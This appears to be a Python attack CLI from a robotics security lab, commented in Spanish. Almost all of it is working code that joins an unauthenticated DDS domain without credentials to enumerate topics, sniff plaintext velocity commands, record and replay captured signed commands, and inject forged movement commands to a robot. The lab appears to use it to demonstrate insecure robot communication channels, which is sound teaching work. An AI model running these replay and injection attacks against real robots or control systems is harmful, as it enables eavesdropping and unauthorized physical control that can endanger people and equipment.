"""Atacante del lab: un solo CLI con las opciones del arco de ataque.

La vulnerabilidad NO está acá: está en el canal (dominio DDS 0 sin autenticación).
Este script simplemente se UNE a ese canal sin credenciales -usando los mismos
helpers que los nodos legítimos- y demuestra qué puede hacer un adyacente de red.

    python -m atacante.cli recon                      # listar topics/participantes
    python -m atacante.cli sniff                       # leer comandos en texto plano
    python -m atacante.cli record --out walk.jsonl --secs 3
    python -m atacante.cli replay --in walk.jsonl
    python -m atacante.cli inject --vx 0.5 --yaw 1.2 --secs 4

Pensado para correr desde Kali sobre la red aislada (Fase 6), pero funciona
igual en el host para depurar (mismo dominio DDS).
"""

import argparse
import json
import time

from cyclonedds.builtin import (
    BuiltinDataReader,
    BuiltinTopicDcpsPublication,
    BuiltinTopicDcpsSubscription,
)

from comun.dds import crear_participante, crear_reader, crear_writer
from comun.mensajes import CmdVel
from config.lab_config import DDS_DOMAIN_ID, TOPIC_CMD


# --- 1. RECON ----------------------------------------------------------------
def cmd_recon(args) -> None:
    """Se une al dominio sin credenciales y enumera lo que hay publicado/suscripto."""
    p = crear_participante()
    pubs = BuiltinDataReader(p, BuiltinTopicDcpsPublication)
    subs = BuiltinDataReader(p, BuiltinTopicDcpsSubscription)
    print(f"[recon] unido al dominio DDS {DDS_DOMAIN_ID} SIN credenciales.")
    print(f"[recon] escuchando descubrimiento {args.secs:.0f}s...\n")

    vistos = {}
    t0 = time.time()
    while time.time() - t0 < args.secs:
        for ep in pubs.take(N=50):
            if not ep.topic_name.startswith("DCPS"):   # ocultar topics internos de DDS
                vistos[("PUB", ep.topic_name)] = ep.type_name
        for ep in subs.take(N=50):
            if not ep.topic_name.startswith("DCPS"):
                vistos[("SUB", ep.topic_name)] = ep.type_name
        time.sleep(0.1)

    if not vistos:
        print("[recon] nada descubierto (¿están corriendo robot/operador?).")
        return
    print("[recon] endpoints descubiertos en el canal del robot:")
    for (rol, topic), tipo in sorted(vistos.items()):
        marca = "  <-- canal de comandos" if topic == TOPIC_CMD else ""
        print(f"   [{rol}] {topic}  ({tipo}){marca}")


# --- 2. SNIFF (eavesdropping) ------------------------------------------------
def cmd_sniff(args) -> None:
    """Reader pasivo: imprime cada comando en texto plano -> confidencialidad rota."""
    p = crear_participante()
    r = crear_reader(p)
    print(f"[sniff] leyendo '{TOPIC_CMD}' en texto plano (Ctrl+C para salir)\n")
    try:
        while True:
            for m in r.take(N=50):
                if hasattr(m, "vx"):
                    print(f"[sniff] seq={m.seq:<5} vx={m.vx:+.2f} vy={m.vy:+.2f} "
                          f"yaw={m.yaw:+.2f}  ts={m.ts:.3f}")
            time.sleep(0.02)
    except KeyboardInterrupt:
        print("\n[sniff] fin.")


# --- 3. RECORD (grabar para replay) ------------------------------------------
def cmd_record(args) -> None:
    """Graba los comandos del canal a un archivo JSONL (con tiempos relativos)."""
    p = crear_participante()
    r = crear_reader(p)
    print(f"[record] grabando {args.secs:.0f}s de '{TOPIC_CMD}' -> {args.out}")
    n = 0
    t0 = time.time()
    with open(args.out, "w") as f:
        while time.time() - t0 < args.secs:
            for m in r.take(N=50):
                if hasattr(m, "vx"):
                    # Capturamos TODO, incluidos nonce/hmac: así el replay reenvía
                    # el comando firmado tal cual (replay fiel contra el canal seguro).
                    f.write(json.dumps({
                        "t_rel": time.time() - t0,
                        "vx": m.vx, "vy": m.vy, "yaw": m.yaw,
                        "seq": m.seq, "ts": m.ts,
                        "nonce": m.nonce, "hmac": m.hmac,
                    }) + "\n")
                    n += 1
            time.sleep(0.01)
    print(f"[record] listo: {n} comandos guardados en {args.out}")


# --- 4. REPLAY ---------------------------------------------------------------
def cmd_replay(args) -> None:
    """Re-publica un archivo grabado respetando los tiempos -> autenticidad rota."""
    with open(args.inp) as f:
        eventos = [json.loads(linea) for linea in f if linea.strip()]
    if not eventos:
        print(f"[replay] {args.inp} está vacío.")
        return

    p = crear_participante()
    w = crear_writer(p)
    time.sleep(0.5)  # descubrimiento
    print(f"[replay] reinyectando {len(eventos)} comandos de {args.inp} "
          f"(el operador no tocó nada)")
    t_arranque = time.time()
    for ev in eventos:
        # esperar hasta el instante relativo original
        objetivo = t_arranque + ev["t_rel"]
        espera = objetivo - time.time()
        if espera > 0:
            time.sleep(espera)
        # Reenvío FIEL: mismos seq/ts/nonce/hmac capturados. Contra el canal
        # vulnerable funciona; contra el seguro lo frena frescura/nonce.
        w.write(CmdVel(vx=ev["vx"], vy=ev["vy"], yaw=ev["yaw"],
                       seq=ev["seq"], ts=ev["ts"],
                       nonce=ev.get("nonce", ""), hmac=ev.get("hmac", "")))
    print("[replay] fin.")


# --- 5. INJECT ---------------------------------------------------------------
def cmd_inject(args) -> None:
    """Publica un comando FORJADO que el operador no pidió -> integridad/control rotos."""
    p = crear_participante()
    w = crear_writer(p)
    time.sleep(0.5)
    hz = 20.0
    total = int(args.secs * hz)
    print(f"[inject] inyectando vx={args.vx:+.2f} vy={args.vy:+.2f} yaw={args.yaw:+.2f} "
          f"durante {args.secs:.0f}s @ {hz:.0f}Hz")
    for seq in range(total):
        w.write(CmdVel(vx=args.vx, vy=args.vy, yaw=args.yaw, seq=seq, ts=time.time()))
        time.sleep(1.0 / hz)
    print("[inject] fin.")


def main() -> None:
    ap = argparse.ArgumentParser(prog="atacante.cli", description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)

    pr = sub.add_parser("recon", help="listar topics/participantes del dominio")
    pr.add_argument("--secs", type=float, default=3.0)
    pr.set_defaults(func=cmd_recon)

    ps = sub.add_parser("sniff", help="leer comandos en texto plano")
    ps.set_defaults(func=cmd_sniff)

    pc = sub.add_parser("record", help="grabar comandos a archivo")
    pc.add_argument("--out", default="walk.jsonl")
    pc.add_argument("--secs", type=float, default=3.0)
    pc.set_defaults(func=cmd_record)

    prp = sub.add_parser("replay", help="reinyectar un archivo grabado")
    prp.add_argument("--in", dest="inp", default="walk.jsonl")
    prp.set_defaults(func=cmd_replay)

    pi = sub.add_parser("inject", help="publicar un comando forjado")
    pi.add_argument("--vx", type=float, default=0.0)
    pi.add_argument("--vy", type=float, default=0.0)
    pi.add_argument("--yaw", type=float, default=0.0)
    pi.add_argument("--secs", type=float, default=4.0)
    pi.set_defaults(func=cmd_inject)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
